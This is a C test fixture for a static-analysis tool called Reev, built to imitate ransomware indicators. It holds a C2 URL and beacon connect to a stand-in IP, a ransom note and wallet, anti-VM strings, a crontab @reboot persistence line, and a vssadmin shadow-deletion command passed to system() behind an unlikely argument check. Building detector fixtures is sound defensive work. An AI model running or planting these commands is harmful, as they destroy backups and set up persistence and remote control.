/* Reev test fixture: synthetic malware indicators for static-analysis tests only.
 * This binary is NEVER executed by Reev or by the test suite. */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

static const char *C2_URL = "http://198.51.100.23/gate.php";
static const char *UA = "User-Agent: Mozilla/5.0 (X11; Linux x86_64)";
static const char *MUTEX = "Global\\ReevFixtureMutex";
static const char *KILLSWITCH = "kill switch expiry 2027-01-01 terminate on deadline";
static const char *RANSOM_NOTE = "Your files have been encrypted. Send 2 bitcoin to 1BoatSLRHtKNngkdXEeobR76b53LETtpyT to decrypt. README_DECRYPT.txt";
static const char *EXTENSIONS = "file.locked file.encrypted sample.crypt";
static const char *SHADOW = "vssadmin delete shadows /all /quiet";
static const char *WALLET = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT";
static const char *TOR = "http://reevfixtureexample.onion/pay";
static const char *ANTI = "VMware VirtualBox QEMU TracerPid /proc/self/status debugger sandbox";
static const char *README_NAME = "README_DECRYPT.txt";
static const char *PERSIST = "crontab -l; echo '@reboot /tmp/.x' | crontab -";

__attribute__((noinline)) int beacon(void) {
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons(443);
    inet_pton(AF_INET, "198.51.100.23", &sa.sin_addr);
    if (fd >= 0) connect(fd, (struct sockaddr *)&sa, sizeof(sa));
    return fd;
}

__attribute__((noinline)) int check_kill_switch(void) {
    time_t now = time(NULL);
    struct tm *tmv = localtime(&now);
    if (tmv && tmv->tm_year + 1900 >= 2027) {
        fprintf(stderr, "%s\n", KILLSWITCH);
        exit(1);
    }
    return 0;
}

__attribute__((noinline)) int wipe(void) {
    int rc = system(SHADOW);
    puts(RANSOM_NOTE);
    puts(EXTENSIONS);
    puts(WALLET);
    return rc;
}

int main(int argc, char **argv) {
    if (argc > 99 && argv[0]) {
        beacon();
        check_kill_switch();
        wipe();
        puts(C2_URL); puts(UA); puts(MUTEX); puts(TOR); puts(ANTI);
        puts(README_NAME); puts(PERSIST);
        unlink("/tmp/.x");
    }
    puts("reev fixture");
    return 0;
}
